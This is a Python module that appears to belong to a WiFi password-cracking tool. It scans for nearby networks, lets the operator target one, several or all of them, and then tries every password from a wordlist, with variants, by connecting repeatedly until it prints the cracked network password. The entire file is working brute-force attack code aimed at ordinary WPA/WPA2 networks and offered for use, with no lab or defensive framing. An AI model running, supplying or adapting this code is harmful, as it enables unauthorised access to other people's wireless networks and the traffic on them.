import os
import sys
import time

import pywifi
from pywifi import const

from .utils import PASSWORDS, CONNECT_TIMEOUT, get_password_variants


# ======================== WIFI HELPERS ========================

def get_wifi_interface():
    """Get the first available WiFi interface."""
    wifi = pywifi.PyWiFi()
    interfaces = wifi.interfaces()
    if not interfaces:
        print("Error: No WiFi adapter found.")
        sys.exit(1)
    return interfaces[0]


def get_network_list(iface):
    """Scan for available WiFi networks."""
    iface.scan()
    time.sleep(3)
    results = iface.scan_results()

    akm_names = {
        const.AKM_TYPE_NONE: 'Open',
        const.AKM_TYPE_WPA: 'WPA',
        const.AKM_TYPE_WPAPSK: 'WPA-PSK',
        const.AKM_TYPE_WPA2: 'WPA2',
        const.AKM_TYPE_WPA2PSK: 'WPA2-PSK',
    }

    networks = []
    seen = set()
    for net in results:
        ssid = net.ssid.strip()
        if not ssid or ssid in seen:
            continue
        seen.add(ssid)
        auth_name = 'Unknown'
        for akm in net.akm:
            if akm in akm_names:
                auth_name = akm_names[akm]
        networks.append((ssid, net.bssid, net.signal, net.akm, auth_name))
    networks.sort(key=lambda x: x[2], reverse=True)
    return networks


def try_connect(iface, ssid, password, akm_list):
    """Attempt to connect using pywifi."""
    iface.disconnect()
    time.sleep(0.05)

    profile = pywifi.Profile()
    profile.ssid = ssid
    profile.auth = const.AUTH_ALG_OPEN
    if const.AKM_TYPE_WPA2PSK in akm_list:
        profile.akm.append(const.AKM_TYPE_WPA2PSK)
        profile.cipher = const.CIPHER_TYPE_CCMP
    elif const.AKM_TYPE_WPAPSK in akm_list:
        profile.akm.append(const.AKM_TYPE_WPAPSK)
        profile.cipher = const.CIPHER_TYPE_TKIP
    else:
        profile.akm.append(const.AKM_TYPE_WPA2PSK)
        profile.cipher = const.CIPHER_TYPE_CCMP
    profile.key = password

    iface.remove_all_network_profiles()
    tmp = iface.add_network_profile(profile)
    iface.connect(tmp)

    elapsed = 0.0
    while elapsed < CONNECT_TIMEOUT:
        time.sleep(0.15)
        elapsed += 0.15
        status = iface.status()
        if status == const.IFACE_CONNECTED:
            return True
        if status == const.IFACE_DISCONNECTED and elapsed > 0.5:
            return False
    iface.disconnect()
    return False


def select_networks(networks):
    """Let the user choose which networks to target."""
    print("\nAvailable WiFi networks:")
    print("  0) All networks")
    for idx, (ssid, bssid, signal, akm_list, auth) in enumerate(networks, 1):
        print("  %d) %s  (%s)  signal: %d  [%s]" % (idx, ssid, bssid, signal, auth))
    print()
    while True:
        choice = input("Select network(s) (comma-separated, 0 for all): ").strip()
        if not choice:
            continue
        try:
            indices = [int(x.strip()) for x in choice.split(',')]
        except ValueError:
            print("Invalid input.")
            continue
        if 0 in indices:
            return networks
        selected = []
        valid = True
        for i in indices:
            if 1 <= i <= len(networks):
                selected.append(networks[i - 1])
            else:
                print("Invalid: %d" % i)
                valid = False
                break
        if valid and selected:
            return selected


# ======================== ONLINE ENTRY POINT ========================

def run_online():
    """Online brute-force mode using pywifi."""
    iface = get_wifi_interface()
    print("Using WiFi adapter: %s" % iface.name())
    print("Scanning (~3 seconds)...")
    networks = get_network_list(iface)

    if not networks:
        print("No WiFi networks found.")
        return

    print("Found %d network(s)." % len(networks))
    targets = select_networks(networks)
    print("\nTargeting %d network(s):" % len(targets))
    for ssid, bssid, signal, akm_list, auth in targets:
        print("  - %s  [%s]" % (ssid, auth))
    print()

    if not os.path.exists(PASSWORDS):
        print("Error: password file not found at %s" % PASSWORDS)
        return

    all_passwords = []
    with open(PASSWORDS, 'r', encoding='utf-8', errors='ignore') as f:
        for line in f:
            pw = line.strip()
            if pw:
                all_passwords.append(pw)

    total_variants = sum(len(get_password_variants(p)) for p in all_passwords)
    total_attempts = total_variants * len(targets)
    attempt = 0
    start = time.time()
    print("Loaded %d base passwords (%d total attempts)\n" % (len(all_passwords), total_attempts))

    for base in all_passwords:
        variants = get_password_variants(base)
        for ssid, bssid, signal, akm_list, auth in targets:
            for variant in variants:
                attempt += 1
                elapsed = time.time() - start
                rate = attempt / elapsed if elapsed > 0 else 0
                print("[%d/%d] (%.1f/s) Trying '%s' on '%s'..." % (
                    attempt, total_attempts, rate, variant, ssid))
                if try_connect(iface, ssid, variant, akm_list):
                    print("\n[SUCCESS] Network: %s | BSSID: %s | Password: %s" % (
                        ssid, bssid, variant))
                    print("Found in %.1f seconds." % (time.time() - start))
                    return

    print("\nNo match after %d attempts (%.1f seconds)." % (attempt, time.time() - start))
